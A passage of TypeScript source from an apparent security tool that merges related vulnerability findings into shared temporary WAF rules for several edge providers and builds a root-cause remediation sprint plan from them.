    const signatureDiscriminator = computeConsolidationSignatureDiscriminator(
      attackClass,
      suggestion.extracted_context
    );
    const groupKey = signatureDiscriminator
      ? `${attackClass}|${routePrefix2}|${hostname ?? '*'}|${signatureDiscriminator}`
      : `${attackClass}|${routePrefix2}|${hostname ?? '*'}`;

    const existing = applicableByGroup.get(groupKey);
    if (existing) {
      existing.entries.push({ findingId, finding, suggestion });
    } else {
      applicableByGroup.set(groupKey, {
        attackClass,
        routePrefix2,
        hostname,
        signatureDiscriminator,
        entries: [{ findingId, finding, suggestion }],
      });
    }
  }

  const consolidatedGroups: ConsolidatedWafGroup[] = [];
  const sprintItems: RemediationSprintItem[] = [];
  const reservedModSecIds = new Set<number>();

  // Deterministic sorted iteration ensures collision-resolved ModSecurity IDs are order-independent.
  const sortedGroupEntries = [...applicableByGroup.entries()].sort(([a], [b]) =>
    a.localeCompare(b)
  );

  for (const [groupKey, bucket] of sortedGroupEntries) {
    const entries = bucket.entries;
    const findingIds = entries.map((e) => e.findingId);
    const highestSeverity = entries.reduce<Severity>(
      (best, entry) =>
        SIM_SEVERITY_RANK[entry.suggestion.severity] > SIM_SEVERITY_RANK[best]
          ? entry.suggestion.severity
          : best,
      'info'
    );
    const recommendedTtlDays = recommendedMitigationTtlDaysForSeverity(highestSeverity);
    const maxTtlDays = maxMitigationTtlDaysForSeverity(highestSeverity);
    const effectiveRouteScope = computeCommonStaticRoutePrefix(
      entries.map((e) => e.suggestion.extracted_context.route_path)
    );
    const sharedMethod = sharedExactValue(
      entries.map((e) => e.suggestion.extracted_context.http_method)
    );
    const sharedParam = sharedExactValue(
      entries.map((e) => e.suggestion.extracted_context.parameter_name)
    );
    const sharedHeader = sharedExactValue(
      entries.map((e) => {
        const ctx = e.suggestion.extracted_context;
        if (ctx.header_name !== null) return ctx.header_name;
        if (bucket.attackClass === 'cve_http_virtual_patch' && ctx.cve_id) {
          return KNOWN_HTTP_CVES[ctx.cve_id]?.header ?? null;
        }
        return null;
      })
    );
    const sharedContentType = sharedExactValue(
      entries.map((e) => e.suggestion.extracted_context.content_type)
    );
    const sharedCve = sharedExactValue(entries.map((e) => e.suggestion.extracted_context.cve_id));
    const sharedPackage = sharedExactValue(
      entries.map((e) => e.suggestion.extracted_context.package_name)
    );

    const sourceFiles = [
      ...new Set(
        entries
          .map((e) => e.suggestion.extracted_context.source_file)
          .filter((f): f is string => f !== null)
      ),
    ].sort();

    const mergedCaveats = [
      ...new Set(entries.flatMap((e) => e.suggestion.extracted_context.caveats)),
    ];

    const consolidatedContext: WafExtractedContext = {
      route_path: effectiveRouteScope,
      http_method: sharedMethod,
      parameter_name: sharedParam,
      header_name: sharedHeader,
      hostname: bucket.hostname,
      content_type: sharedContentType,
      cve_id: sharedCve,
      package_name: sharedPackage,
      source_file: sourceFiles[0] ?? null,
      caveats: mergedCaveats,
    };

    const attackClass = bucket.attackClass;
    const mitigationKind: MitigationKind =
      attackClass === 'credential_stuffing_rate_abuse'
        ? 'rate_limit'
        : attackClass === 'sensitive_endpoint_exposure'
          ? 'edge_block'
          : 'waf_rule';
    const meta = ATTACK_CLASS_METADATA[attackClass];
    const targetScope = buildTargetScope(consolidatedContext);
    const isUnscoped =
      consolidatedContext.route_path === null && attackClass !== 'sensitive_endpoint_exposure';
    const fpRisk = isUnscoped
      ? bumpFalsePositiveRisk(meta.baseFalsePositiveRisk)
      : meta.baseFalsePositiveRisk;
    const fpNotes = [
      ...meta.falsePositiveNotes,
      ...(isUnscoped
        ? [
            'No concrete HTTP route was extracted across consolidated findings; narrow to affected routes before enforcing.',
          ]
        : []),
      ...mergedCaveats,
    ];
    const coverageGaps = [
      ...meta.coverageGaps,
      `Consolidated temporary mitigation covering ${entries.length} finding(s): does not fix underlying defects, does not close any finding, and must be retired only after all ${entries.length} finding(s) are verified fixed.`,
    ];

    const sigSpec = buildAttackSignatureSpec(attackClass, consolidatedContext);
    const groupRuleSeed = `consolidated:${groupKey}`;

    const rules: WafProviderRule[] = [
      buildCloudflareRule(
        attackClass,
        mitigationKind,
        sigSpec,
        consolidatedContext,
        targetScope,
        fpRisk,
        fpNotes,
        coverageGaps,
        recommendedTtlDays
      ),
      buildAwsWafRule(
        attackClass,
        mitigationKind,
        sigSpec,
        consolidatedContext,
        targetScope,
        fpRisk,
        fpNotes,
        coverageGaps,
        recommendedTtlDays
      ),
      buildModSecurityRule(
        attackClass,
        mitigationKind,
        sigSpec,
        consolidatedContext,
        targetScope,
        groupRuleSeed,
        fpRisk,
        fpNotes,
        coverageGaps,
        recommendedTtlDays,
        reservedModSecIds
      ),
      buildNginxRule(
        attackClass,
        mitigationKind,
        sigSpec,
        consolidatedContext,
        targetScope,
        fpRisk,
        fpNotes,
        coverageGaps,
        recommendedTtlDays
      ),
      buildCloudArmorRule(
        attackClass,
        mitigationKind,
        sigSpec,
        consolidatedContext,
        targetScope,
        fpRisk,
        fpNotes,
        coverageGaps,
        recommendedTtlDays
      ),
      buildFastlyRule(
        attackClass,
        mitigationKind,
        sigSpec,
        consolidatedContext,
        targetScope,
        fpRisk,
        fpNotes,
        coverageGaps,
        recommendedTtlDays
      ),
      buildEnvoyRule(
        attackClass,
        mitigationKind,
        sigSpec,
        consolidatedContext,
        targetScope,
        fpRisk,
        fpNotes,
        coverageGaps,
        recommendedTtlDays
      ),
    ];

    const wcuBefore = entries.reduce(
      (sum, entry) => sum + computeAwsWcuForRules(entry.suggestion.rules),
      0
    );
    const wcuAfter = computeAwsWcuForRules(rules);
    const wcuSaved = Math.max(0, wcuBefore - wcuAfter);
    const rulesSaved = Math.max(0, entries.length - 1);

    const scopeLabel = effectiveRouteScope ?? bucket.routePrefix2;
    const hostSuffix = bucket.hostname ? ` on ${bucket.hostname}` : '';
    const dueDays = recommendedFollowupDueDaysForSeverity(highestSeverity);
    const priority = defaultFollowupPriorityForSeverity(highestSeverity);
    const filesNote =
      sourceFiles.length > 0 ? ` Affected files: ${sourceFiles.slice(0, 8).join(', ')}.` : '';

    const unifiedFollowup: RecommendedFollowupBlueprint = {
      title: sanitizeAsciiSingleLine(
        `Root-cause sprint fix (${entries.length} findings): ${meta.label} across ${scopeLabel}${hostSuffix}`,
        300
      ),
      remediation_kind: meta.remediationKind,
      root_cause_summary: sanitizeAsciiSingleLine(
        `${meta.rootCauseTemplate} Covers ${entries.length} finding(s) [${findingIds.join(', ')}] sharing ${scopeLabel}${hostSuffix}. A consolidated temporary WAF rule does not fix any of these findings.`,
        4000
      ),
      fix_plan: sanitizeAsciiSingleLine(
        `${meta.fixPlanTemplate} Apply shared fix consistently across all ${entries.length} endpoints under ${scopeLabel}${hostSuffix}.${filesNote} Retire the consolidated temporary WAF rule only after every covered finding is verified fixed.`,
        8000
      ),
      verification_criteria: sanitizeAsciiSingleLine(
        `${meta.verificationTemplate} Confirm all ${entries.length} covered findings [${findingIds.join(', ')}] report clean in Panoptes before retiring the consolidated edge rule.`,
        4000
      ),
      recommended_due_days: dueDays,
      priority,
      waf_cleanup_required: true,
    };

    consolidatedGroups.push({
      group_key: groupKey,
      attack_class: attackClass,
      mitigation_kind: mitigationKind,
      route_prefix_2_segments: bucket.routePrefix2,
      effective_route_scope: effectiveRouteScope,
      hostname: bucket.hostname,
      highest_severity: highestSeverity,
      recommended_ttl_days: recommendedTtlDays,
      max_ttl_days: maxTtlDays,
      finding_ids: findingIds,
      finding_count: entries.length,
      rules_saved_count: rulesSaved,
      estimated_wcu_before: wcuBefore,
      estimated_wcu_after: wcuAfter,
      estimated_wcu_saved: wcuSaved,
      source_files: sourceFiles,
      rules,
      unified_followup: unifiedFollowup,
    });

    const routeSlug =
      bucket.routePrefix2.replace(/[^A-Za-z0-9]+/g, '-').replace(/^-+|-+$/g, '') || 'generic';
    const hostSlug = bucket.hostname
      ? `-${bucket.hostname.replace(/[^A-Za-z0-9]+/g, '-').replace(/^-+|-+$/g, '')}`
      : '';
    const sigSlug = bucket.signatureDiscriminator
      ? `-${bucket.signatureDiscriminator.replace(/[^A-Za-z0-9]+/g, '-').replace(/^-+|-+$/g, '')}`
      : '';

    sprintItems.push({
      workstream_id: sanitizeAsciiSingleLine(
        `ws-waf-${meta.shortSlug}-${routeSlug}${hostSlug}${sigSlug}`,
        120
      ),
      title: unifiedFollowup.title,
      priority: unifiedFollowup.priority,
      remediation_kind: unifiedFollowup.remediation_kind,
      recommended_due_days: unifiedFollowup.recommended_due_days,
      covered_finding_ids: findingIds,
      affected_files: sourceFiles,
      shared_root_cause: unifiedFollowup.root_cause_summary,
      shared_code_fix: unifiedFollowup.fix_plan,
      verification_criteria: unifiedFollowup.verification_criteria,
      waf_cleanup_required: true,
      consolidated_group_key: groupKey,
    });
  }

  for (const item of nonApplicable) {
    sprintItems.push({
      workstream_id: sanitizeAsciiSingleLine(`ws-direct-${item.finding_id}`, 120),
      title: item.recommended_followup.title,
      priority: item.recommended_followup.priority,
      remediation_kind: item.recommended_followup.remediation_kind,
      recommended_due_days: item.recommended_followup.recommended_due_days,
      covered_finding_ids: [item.finding_id],
      affected_files: [],
      shared_root_cause: item.recommended_followup.root_cause_summary,
      shared_code_fix: item.recommended_followup.fix_plan,
      verification_criteria: item.recommended_followup.verification_criteria,
      waf_cleanup_required: false,
      consolidated_group_key: null,
    });
  }

  consolidatedGroups.sort((a, b) => {
    const sevDiff = SIM_SEVERITY_RANK[b.highest_severity] - SIM_SEVERITY_RANK[a.highest_severity];
    if (sevDiff !== 0) return sevDiff;
    if (b.finding_count !== a.finding_count) return b.finding_count - a.finding_count;
    return a.group_key.localeCompare(b.group_key);
  });

  sprintItems.sort((a, b) => {
    const pDiff = (PRIORITY_SORT_ORDER[a.priority] ?? 9) - (PRIORITY_SORT_ORDER[b.priority] ?? 9);
    if (pDiff !== 0) return pDiff;
    if (a.recommended_due_days !== b.recommended_due_days) {
      return a.recommended_due_days - b.recommended_due_days;
    }
    return a.workstream_id.localeCompare(b.workstream_id);
  });

  const totalRulesSaved = consolidatedGroups.reduce((sum, g) => sum + g.rules_saved_count, 0);
  const totalWcuBefore = consolidatedGroups.reduce((sum, g) => sum + g.estimated_wcu_before, 0);
  const totalWcuAfter = consolidatedGroups.reduce((sum, g) => sum + g.estimated_wcu_after, 0);
  const totalWcuSaved = Math.max(0, totalWcuBefore - totalWcuAfter);

  return {
    classification: MITIGATION_CLASSIFICATION,
    is_remediation: false,
    remediation_required: true,
    mitigation_disclaimer: MITIGATION_DISCLAIMER,
    total_findings: findings.length,
    applicable_findings_count: applicableCount,
    non_applicable_findings_count: nonApplicable.length,
    consolidated_groups_count: consolidatedGroups.length,
    rules_saved_count: totalRulesSaved,
    rules_saved_across_all_providers: totalRulesSaved * NATIVE_WAF_PROVIDERS.length,
    estimated_wcu_before: totalWcuBefore,
    estimated_wcu_after: totalWcuAfter,
    estimated_wcu_saved: totalWcuSaved,
    consolidated_groups: consolidatedGroups,
    non_applicable_findings: nonApplicable,
    remediation_sprint_plan: {
      headline: sanitizeAsciiSingleLine(
        `Root-Cause Remediation Sprint Plan: ${findings.length} finding(s) organized into ${sprintItems.length} workstream(s) (${consolidatedGroups.length} temporary WAF group(s), ${totalRulesSaved} duplicate rule(s) saved per provider, ${nonApplicable.length} direct non-WAF finding(s))`,
        300
      ),
      total_workstreams: sprintItems.length,
      waf_retirement_note:
        'Consolidated temporary WAF rules reduce edge rule sprawl while engineering remediates root causes. Never close a finding based on an active WAF rule; retire each consolidated rule only after every finding ID in its group is verified fixed.',
      items: sprintItems,
    },
  };
}
